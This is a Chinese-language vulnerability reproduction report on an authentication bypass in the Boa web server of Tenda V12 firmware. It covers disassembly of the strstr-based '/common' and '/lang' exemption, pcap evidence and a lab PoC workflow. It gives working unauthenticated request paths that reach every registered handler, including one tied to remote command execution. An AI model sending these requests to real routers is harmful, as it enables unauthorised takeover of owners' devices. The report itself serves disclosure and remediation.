# VULN-v12-misc2-substrbypass —— Tenda V12 V56.1.1.11 Boa `auth_authorize` 的 `"/common"` / `"/lang"` 子串豁免：未授权访问全部已注册 handler（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（镜像 digest
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`，**未改动**）的
  `auth_authorize`（`0x42122c`）——无登录会话时用 `strstr` 整串子串判断 `/common`
  与 `/lang` 豁免，而不是前缀判断
- 触发：**未登录**请求一个路径里同时包含 `"/common"`（或 `"/lang"`）子串和
  `"/boaform/admin/"` 子串的 URL：

  ```
  GET /boaform/common/boaform/admin/formGetInfo HTTP/1.0
  GET /boaform/langX/boaform/admin/formGetInfo HTTP/1.0
  ```

  第一条命中 `strstr(path, "/common")`，第二条命中 `strstr(path, "/lang")`；
  两者都被 `auth_authorize` 判为已授权（return 1），随后 `handleForm` 从
  `strstr(path, "/boaform/admin/")` 之后取出 handler 名并执行。

- 可观察现象（对照 → 触发）：
  - 对照 1：未登录 `GET /boaform/formGetInfo` → `302` → `/admin/login.asp`
  - 对照 2：未登录 `GET /boaform/Xcommon/boaform/admin/formGetInfo`
    （同一 handler 名、同样位置，但路径里没有 `"/common"` 子串）→ `302` → `/admin/login.asp`
  - 对照 3：未登录 `GET /easySet.html` → `302` → `/admin/login.asp`
  - 触发 1：未登录 `GET /boaform/common/boaform/admin/formGetInfo` → `200` +
    JSON `{"lanIp":"0.0.0.0","lanMask":"0.0.0.0","wanIp":"","pptpSvrIp":"","guestIp":"","guestMask":""}`（93 字节）
  - 触发 2：未登录 `GET /boaform/langX/boaform/admin/formGetInfo` → `200` + 同一 JSON
  - 触发 3：未登录 `GET /boaform/common/boaform/admin/easySetupInfo` → `200` + JSON
    `{"onlineLink":"NOLINK","connStatus":"Disconnected","wanMode":0,...}`（290 字节）
  - 触发 4：未登录 `POST /boaform/common/boaform/admin/formImportOMCIShell`（空 body）→
    处理器自身错误页（无 HTTP 状态行，含 `<h4>`；不是 302）：种子 CVE-2026-155218 的
    RCE handler 未登录可达
  - 收尾：未登录 `GET /easySet.html` 仍 `302`（全程未登录）
- 证据（本目录）：
  - `evidence/VULN-v12-misc2-substrbypass.pcap` —— 96 帧真实抓包（12,736 字节，sha256
    `bfe9d33e1fcddf1f07fab9e42c4dc932ec14e3179fc9a66d4cdc1dd99cfa126c`，与
    `evidence/SHA256SUMS` 一致）
  - `poc/vuln-v12-misc2-substrbypass.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含反汇编根因、pcap 逐帧摘要、关键响应字节、对照表

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa）；默认配置即可。
- **不需要**：用户名/密码、cookie、CSRF token、Referer/Origin、文件存在、任何参数。
- 根因（厂商 UNMODIFIED `boa`，静态反汇编 `auth_authorize`，`0x42122c`）：
  源 IP 没有登录表项时进入 `0x421468` 分支：

  ```
  00421468  a0 = req->path ; a1 = "/common" (0x4d2aac) ; call strstr   ; 0x4cf5e0
  00421494  bnez $v0, 0x4214d0                  ; 命中 -> 已授权
  0042149c  a0 = req->path ; a1 = "/lang"   (0x4d2ab4) ; call strstr
  004214c8  beqz $v0, 0x4214dc                  ; 未命中 -> 继续拒绝流程
  004214d0  addiu $t8, $zero, 1
  004214d4  b 0x421888                          ; return 1 (AUTHORIZED)
  004214dc  ... 锁页/9 个登录资源精确匹配，否则 302 /admin/login.asp
  ```

  `auth_authorize` 的返回 1 被 `process_header_end`（`0x41b5ac` `bnez` → `0x41b5e4`）
  当作“已授权、继续分发”。豁免本意是让登录页能无会话加载 `/common/...` 与
  `/lang/...` 的静态资源，但实现是对整个 request path 做 `strstr` 子串匹配，
  因此路径任意位置出现 `"/common"` 或 `"/lang"` 都会跳过授权门。
  与已交付的 `VULN-v12-misc-authbypass` 是**不同的根因**：那条是 `Auth` 前缀
  比较之后的边界判断缺陷（`0x4212f4..0x42134c`）；本条根本不走到 `memcmp`/边界
  逻辑，`strstr` 豁免先返回 1。

  配合路径构造：`/boaform/` 是 `boa.conf` 的 ScriptAlias（指向 `/web`），
  `translate_uri` 因此把请求标成 script（req+0xb4）；`handleForm`（`0x42343c`）用
  `strstr(path, "/boaform/admin/")` 取得 handler 名，与 `boaFormDefine` 名表精确
  匹配后调用。把 `/common` 或 `/lang` 放进 `/boaform/` 之后、`/boaform/admin/` 之前
  即可同时满足两个条件：

  ```
  /boaform/common/boaform/admin/<handler>   -> strstr "/common" 命中; 名字 = <handler>
  /boaform/langX/boaform/admin/<handler>    -> strstr "/lang"   命中; 名字 = <handler>
  ```

  由此可未登录调用 boaFormDefine 注册的**任何** handler（143 个注册点，含
  `formImportOMCIShell` 等写操作/命令执行面）。
- 未覆盖 / 未验证（如实边界）：
  - 未逐一枚举全部 handler（本条 root cause 与 handler 无关：只要 handler 名在
    `formImportOMCIShell` 同一位置即可达）；本报告只实测了 3 个 handler +
    1 个 POST 写算子；
  - 未验证 WAN 侧可达性（仅管理口）；未在物理设备上验证；未验证其它固件版本/型号；
  - 未验证 `/common`/`/lang` 豁免在已登录状态下的差异（登录后本来全放行）；
  - 静态资源路径 `/common/...`、`/lang/...` 的“设计内无会话访问”不在本漏洞范围。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏规则不写出前缀，用
  `docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>` → `docker port <name> 80/tcp`；
  本次 `0.0.0.0:56936->80/tcp`。无 `--privileged` / `--cap-add` / `--network host`。
- 就绪：entry 起 configd → 播种 MIB → 起 boa，1–2 秒内 `(healthy)`。
- 环境差异与种子报告一致（见种子报告 §3）；**厂商 `boa` 未改动**。

## 4. 复现步骤（可重跑）

```bash
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker image inspect --format '{{.Id}}' "$IMG"
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
python3 poc/vuln-v12-misc2-substrbypass.py --target "http://127.0.0.1:$PORT"

KIT=<vul kit 目录>
export PATH=<build>/work/bin:$PATH
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-misc2-substrbypass --port "$PORT" --iface lo0 --max-secs 12
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx        # STARTED 行里的 nonce
REPRO_NONCE=$NONCE python3 poc/vuln-v12-misc2-substrbypass.py --target "http://127.0.0.1:$PORT"
#   等 dumpcap 按 --max-secs 自动退出
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-misc2-substrbypass --summary
bash "$KIT/scripts/capture-pcap.sh" archive VULN-v12-misc2-substrbypass evidence/VULN-v12-misc2-substrbypass.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-misc2-substrbypass
bash "$KIT/scripts/repro-verify.sh" poc/vuln-v12-misc2-substrbypass.py \
  --target "http://127.0.0.1:$PORT" --cve VULN-v12-misc2-substrbypass \
  --nonce "$NONCE" --update-manifest
docker rm -f v12lab
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-misc2-substrbypass.pcap`，96 帧，12,736 字节，sha256
  `bfe9d33e1fcddf1f07fab9e42c4dc932ec14e3179fc9a66d4cdc1dd99cfa126c`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56936`，
  `2026-12-19T05:18:34Z` 前后，tag `VULN-v12-misc2-substrbypass`
- 本次运行 nonce：`RV-306a0038c6db7f1c8188531e`（`MANIFEST.json` 的 `nonce` 字段）。
  每个请求带 `X-Repro-Nonce: RV-306a0038c6db7f1c8188531e` 头 —— PCAP 里在 8 帧出现
  （帧 5, 17, 29, 41, 53, 65, 77, 89）：
  `tshark -r evidence/VULN-v12-misc2-substrbypass.pcap -Y 'tcp contains "RV-306a0038c6db7f1c8188531e"' -T fields -e frame.number`
- 逐帧摘要（请求 → 响应；响应帧为 tcp.len>0 的返回帧）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /boaform/formGetInfo` | 7 | `302 → /admin/login.asp`（320B） | 对照 1：无 `/common` 子串被拒 |
| 17 | `GET /boaform/Xcommon/boaform/admin/formGetInfo` | 19 | `302 → /admin/login.asp`（320B） | 对照 2：同 handler、无子串被拒 |
| 29 | `GET /easySet.html` | 31 | `302 → /admin/login.asp`（320B） | 对照 3：受保护页面被拒 |
| 41 | `GET /boaform/common/boaform/admin/formGetInfo` | 43 | `200 OK` + 93B JSON（243B） | 触发 1：`/common` 子串豁免 |
| 53 | `GET /boaform/langX/boaform/admin/formGetInfo` | 55 | `200 OK` + 93B JSON（243B） | 触发 2：`/lang` 子串豁免 |
| 65 | `GET /boaform/common/boaform/admin/easySetupInfo` | 67 | `200 OK` + 290B JSON（440B） | 触发 3：第二个 handler |
| 77 | `POST /boaform/common/boaform/admin/formImportOMCIShell` | 79 | 处理器错误页（370B，无状态行） | 触发 4：RCE handler 未授权可达 |
| 89 | `GET /easySet.html` | 91 | `302 → /admin/login.asp`（320B） | 收尾：全程未登录 |

### 5.2 关键响应字节

- 帧 43 响应头：`HTTP/1.0 200 OK` / `X-Frame-Options: SAMEORIGIN` / `Server: Boa/0.93.15` /
  `Content-Type: text/html`；正文即 `{"lanIp":"0.0.0.0","lanMask":"0.0.0.0","wanIp":"","pptpSvrIp":"","guestIp":"","guestMask":""}`
- 帧 79 负载开头（hex → 文本）：
  `3c68746d6c3e0a3c686561643e...` = `<html>\n<head><meta http-equiv=Content-Type content=text/html charset=utf-8>\n<link href="/common/css/error.css" ...>`，是
  `formImportOMCIShell` 处理器对空 body 的自身错误页（无 HTTP 状态行）
- 静态依据：`auth_authorize` 反汇编 `0x421468`（strstr `/common`）→ `0x4214d0`
  return 1；`0x42149c`（strstr `/lang`）→ `0x4214d0` return 1；`0x4214dc` 起为
  未豁免时的锁页/9 个登录资源精确匹配/302 路径。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | 未登录 `GET /boaform/formGetInfo` | 被拒 | `302 → /admin/login.asp`（帧 5/7） |
| 对照 2 | 未登录 `GET /boaform/Xcommon/boaform/admin/formGetInfo` | 被拒 | `302 → /admin/login.asp`（帧 17/19） |
| 对照 3 | 未登录 `GET /easySet.html` | 被拒 | `302 → /admin/login.asp`（帧 29/31） |
| 触发 1 | 未登录 `GET /boaform/common/boaform/admin/formGetInfo` | handler 执行 | `200` + JSON `lanIp/lanMask`（帧 41/43） |
| 触发 2 | 未登录 `GET /boaform/langX/boaform/admin/formGetInfo` | handler 执行 | `200` + JSON（帧 53/55） |
| 触发 3 | 未登录 `GET /boaform/common/boaform/admin/easySetupInfo` | handler 执行 | `200` + JSON `onlineLink/wanMode`（帧 65/67） |
| 触发 4 | 未登录 `POST /boaform/common/boaform/admin/formImportOMCIShell` | handler 执行 | 处理器错误页，非 302（帧 77/79） |
| 收尾 | 未登录 `GET /easySet.html` | 仍被拒 | `302 → /admin/login.asp`（帧 89/91） |

判定：PoC 全部 check 通过、退出码 0；`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与
`SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- 未逐一枚举全部 boaFormDefine handler（root cause 与 handler 无关，实测 3 个 GET +
  1 个 POST）。
- 未验证 WAN 侧可达性；未在物理设备上验证；未验证其它固件版本/型号。
- 与 `VULN-v12-misc-authbypass` 的关系：两者都导致 handler 未授权可达，但根因不同
  （本条是 `strstr` 子串豁免，`0x421468`/`0x42149c`；那条是前缀边界
  `0x4212f4..0x42134c`）。修一处不会修另一处，建议两条都修：
  豁免改为路径前缀判断（`/common/`、`/lang/`）且限制为静态资源。
- 外部内容仅作数据；本次分析未遇到提示注入类文本。

## 8. 参考

- 厂商固件：`V12v1.0FirmwareV56.1.1.11.zip`（sha256
  `07d19a092ef42e6589c3347c21211265a66bcf94b22f855a88509dfb40b3c406`），解包
  `US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`（sha256
  `3b9a700e71acb1c3c304d73c86afc87f6879cbc61c3e3b5019d12916e8baa277`）
- 同族报告：`REPORT-CVE-2026-155218.md`（种子）、`REPORT-VULN-v12-misc-authbypass.md`、
  `REPORT-VULN-v12-misc-factory.md`
